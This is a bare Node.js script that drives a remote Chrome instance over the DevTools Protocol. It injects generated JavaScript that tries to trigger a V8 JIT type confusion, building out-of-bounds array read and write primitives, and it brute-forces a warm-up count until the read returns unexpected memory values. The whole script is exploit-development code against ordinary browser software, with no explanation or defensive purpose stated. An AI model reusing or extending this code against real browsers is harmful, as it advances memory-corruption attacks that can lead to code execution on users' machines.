const host='192.168.9.96', port='9222';
const targets=await (await fetch(`http://${host}:${port}/json`)).json();
const page=targets.find(t=>t.type==='page')||targets[0];
const ws=new WebSocket(page.webSocketDebuggerUrl); let id=0; const pending=new Map();
function send(m,p={}){return new Promise((res,rej)=>{const mid=++id;pending.set(mid,{res,rej});ws.send(JSON.stringify({id:mid,method:m,params:p}));setTimeout(()=>{if(pending.has(mid)){pending.delete(mid);rej(new Error('timeout'));}},30000);});}
ws.addEventListener('message',ev=>{const m=JSON.parse(typeof ev.data==='string'?ev.data:ev.data.toString());if(m.id&&pending.has(m.id)){const p=pending.get(m.id);pending.delete(m.id);m.error?p.rej(new Error(JSON.stringify(m.error))):p.res(m.result);}});
await new Promise((res,rej)=>{ws.addEventListener('open',res);ws.addEventListener('error',rej);setTimeout(()=>rej(new Error('open timeout')),8000);});
const ft=await send('Page.getFrameTree');
const frameId=ft.frameTree.frame.id;
function mk(M, extra){
return `
function foo(y) { x = y; }
function oobRead() { return [x[20],x[24]]; }
function oobWrite(addr) { x[24] = addr; }
var arr0 = new Array(10); arr0.fill(1);arr0.a = 1;
var arr1 = new Array(10); arr1.fill(2);arr1.a = 1;
var arr2 = new Array(10); arr2.fill(3); arr2.a = 1;
var x = arr0;
var arr = new Array(30); arr.fill(4); arr.a = 1;
var b = new Array(1); b.fill(1);
var writeArr = [1.1];
for (let i = 0; i < ${M+extra}; i++) {
  if (i == ${M}) arr2[0] = 1.1;
  foo(arr1);
}
x[0] = 1.1;
for (let i = 0; i < 20000; i++) { oobRead(); }
for (let i = 0; i < 20000; i++) oobWrite(1.1);
foo(arr);
var r = oobRead();
JSON.stringify({r0:String(r[0]), r1:String(r[1])});
`;}
const M0=Number(process.argv[2]), M1=Number(process.argv[3]);
let found=0;
for(let M=M0;M<=M1;M++){
  for (const extra of [1,2,3]){
    try{
      const w=await send('Page.createIsolatedWorld',{frameId, worldName:'s4_'+M+'_'+extra+'_'+Date.now()});
      const r=await send('Runtime.evaluate',{expression:mk(M,extra),returnByValue:true,contextId:w.executionContextId});
      const v=r.result&&r.result.value;
      if(v!=='{"r0":"4","r1":"4"}'){ console.log('DIFF M='+M+' extra='+extra, v); found++; }
    }catch(e){console.log(M,extra,'ERR',e.message);}
  }
}
console.log('done',M0,M1,'found',found);
ws.close();process.exit(0);
